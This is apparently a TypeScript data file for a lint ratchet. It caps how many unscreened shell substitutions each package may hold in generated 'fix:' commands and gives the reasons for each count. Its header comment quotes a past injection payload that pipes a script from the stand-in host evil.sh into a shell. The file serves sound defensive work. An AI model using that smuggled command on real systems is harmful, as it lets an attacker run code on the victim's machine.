// The ratchet under `scripts/fix-shell-arg.ts`: how many `${…}` substitutions in each package sit
// in a SHELL COMMAND POSITION inside a `fix:` value, unscreened. The number may FALL and may never
// rise. Data only — the rule owns what it does with these.
//
// WHY A COUNT AND A SENTENCE. Every site pinned here is a claim that the value cannot carry shell
// syntax — usually because it is a literal this process wrote, or a name a schema already parsed.
// That claim holds exactly until the value arrives from a URL, a header, a database row or a file
// on disk, which is where the one that shipped came from: `x g route /$(curl -s http://evil.sh|sh)`
// was the rendered `fix:` for an unauthenticated GET against any unrouted path. The sentence is
// where a human says which side of that line a package's fix lines sit on.
//
// Shrink it with `bun run scripts/fix-shell-arg.ts --unpin <pkg>[,<pkg>]`, which lowers a count to
// what is measured and refuses to raise one. Raising a count is a hand edit, in a review.

/** Where the table lives, so a stale-pin finding can name the file to edit. */
export const FIX_SHELL_PINS_FILE = 'scripts/lib/fix-shell-arg-pins.ts';

export interface FixShellArgPin {
  /** How many sites this package is allowed to hold today. */
  readonly count: number;
  /** Why those values cannot carry shell syntax. Named sources, never "false positives". */
  readonly reason: string;
}

/**
 * Measured 2026-09-06, on the first run of the rule — the counts the command itself re-derives in
 * `data.counts`, so no number here is a claim `bun run fix-shell-arg --json` cannot check.
 *
 * `@ultimat3/core` is deliberately NOT absent: it holds `renderFixShellArg` and still splices
 * un-screened values of its own, which is the same shape as `@ultimat3/auth` holding
 * `timingSafeEqual` and — measured — being the one package with no `===` on a secret.
 */
export const FIX_SHELL_ARG_PINS: Readonly<Record<string, FixShellArgPin>> = {
  // 73 → 75: schema-drift.ts' repairFix splices db's own SchemaDifference.name into `x db gen`.
  // why: that name is a declared identifier or the fixed label `replica identity full`, never input.
  // why: +2 — framework-env.ts splices CURSOR_SECRET_KEY and STORAGE_SIGNING_SECRET_KEY, two
  // module constants naming env keys, into `export <KEY>="$(openssl rand -hex 32)"`; never runtime data.
  // why: 72 → 77 (31.28.0) — cmd-repro.ts' two already pass renderFixShellArg inside a conditional
  // the count cannot see into; guards.ts' three splice GUARD_DIR, the module constant `guards`.
  // 24 → 25: scaffold-first-run.ts' stepFinding still builds its `fix:` as one template —
  // `cd ${renderFixShellArg(dir, …)} && ${appBin(dir)} ${step.args.join(' ')}`. Main has since
  // rebuilt it as words quoted one by one, which erases the site; this branch was cut before that
  // rewrite landed, so the tree holds one more site than origin/main measured, not new debt.
  // why: `dir` is the app directory this process itself scaffolded — the finding's own `at:` —
  // never a request, a file's text or the network; the sentence the row's prose already states.
  // why: 24 → 27 (31.28.0) — the upgrade-fixtures harness: a cache dir under this checkout, a
  // mkdtemp dir this run made, and FIXTURE_VERSIONS, a module constant of release numbers.
  // why: 7 → 8 (PR #1782 review) — pr-ready's fix for mergeability GitHub has not computed yet
  // re-runs `pr-ready.ts ${n}`: the same digits-only pull request number as its other four sites.
  // why: 8 → 10 (PR #1782 review, rounds 2–4) — pr-threads' failed-resolve fix re-runs
  // `--resolve ${run.rerunArgs}`: the checked PR number and verdict paths, each through quoteArg; pr-ready's red-checks fix names the head commit
  // (`${head}`, 40 hex digits from GitHub's schema-parsed answer) and pr-threads' re-run names the
  // digits-only pull request number: neither can carry shell syntax.
  // why: 10 → 11 (sweep 2) — pr-threads' unreadable-head fix names `gh pr view ${n}`: the same
  // digits-only pull request number (`String(pr)`, parsed as an integer by the CLI).
  // why: 11 → 14 (sweep 2, #1790 review; 15 measured, then the empty-file fix became an edit) — pr-threads' header repair and empty-file fixes name
  // the verdict paths (`${all}`, `${rest.join(' ')}`, each through quoteArg) and the digits-only
  // PR number (`${n}`, `String(pr)`): none can carry shell syntax.
  scripts: {
    count: 14,
    reason:
      "why: `lib/release-preflight.ts:40,53` splice `rerun`, a whole command `releaseInvocation` builds whose one free value, `--version`, has already passed `readReleaseVersion`'s semver check — no one-argument screen carries a command of several words; `roadmap.ts:170` joins literal paths from `REQUIRED_ARTIFACTS` in the same file; `pr-ready-verdict.ts`' five splice `n`, `String(pr.number)` of a pull request number `readSnapshot` refuses unless it is a JSON number — digits only, never shell syntax — or `head`, the head commit's hex SHA as GitHub answered it; `pr-threads-plan.ts` splices the same digits-only `pr`. Every other scripts site was screened in plan 101b sweep 8b.",
  },
  db: {
    count: 5,
    reason:
      'why: `pool-worker.ts:66,85` splice `POOL_MAX_ENV`, the module constant `DATABASE_POOL_MAX`, and `needed`, `container.max` and `lower`, integers the process computed from its own job slots (`lower` holds one integer and literal text) — no value reaches them from input, so none can carry shell syntax.',
  },
};
